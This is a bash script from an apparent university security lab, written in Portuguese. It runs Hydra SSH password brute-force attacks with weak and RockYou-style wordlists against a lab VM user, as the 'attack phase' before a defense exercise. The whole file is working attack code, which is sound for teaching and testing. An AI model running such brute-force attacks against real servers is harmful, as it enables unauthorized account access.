#!/bin/bash
# =============================================================================
# SCRIPT DE ATAQUE - Brute Force SSH com Hydra
# Disciplina: Segurança da Informação
# Fase: Ataque (executar ANTES da defesa)
# VM Atacante: Kali Linux
# VM Alvo:     Ubuntu Server (SSH na porta 22)
#
# AVISO: Use APENAS em ambiente controlado (Host-only/NAT).
#        Uso em redes não autorizadas é crime (Lei 12.737/2012).
# =============================================================================

TARGET_IP="192.168.56.101"   # IP da VM vítima — altere conforme seu ambiente
USERNAME="labuser"            # Usuário alvo
PORT=22
THREADS=4

echo "=============================================="
echo " FASE 1 — ATAQUE BRUTE FORCE SSH com Hydra"
echo "=============================================="
echo "[*] Alvo:      $TARGET_IP:$PORT"
echo "[*] Usuário:   $USERNAME"
echo "[*] Início:    $(date)"
echo ""

# -------------------------------------------------
# ETAPA 1A: Ataque com senha FRACA (deve ter sucesso rapidamente)
# -------------------------------------------------
echo "[+] ETAPA 1A: Testando senhas fracas..."
hydra -l "$USERNAME" \
      -P ./wordlists/weak_passwords.txt \
      -t "$THREADS" \
      -f \
      -V \
      -o ./logs/hydra_weak_result.txt \
      ssh://"$TARGET_IP":"$PORT"

echo ""
echo "[*] Resultado salvo em: logs/hydra_weak_result.txt"

# -------------------------------------------------
# ETAPA 1B: Ataque com wordlist completa (RockYou)
# -------------------------------------------------
echo ""
echo "[+] ETAPA 1B: Ataque com wordlist maior (RockYou simulado)..."
hydra -l "$USERNAME" \
      -P ./wordlists/passwords.txt \
      -t "$THREADS" \
      -f \
      -V \
      -o ./logs/hydra_full_result.txt \
      ssh://"$TARGET_IP":"$PORT"

echo ""
echo "[*] Fim do ataque: $(date)"
echo "[*] Verifique os logs em ./logs/"
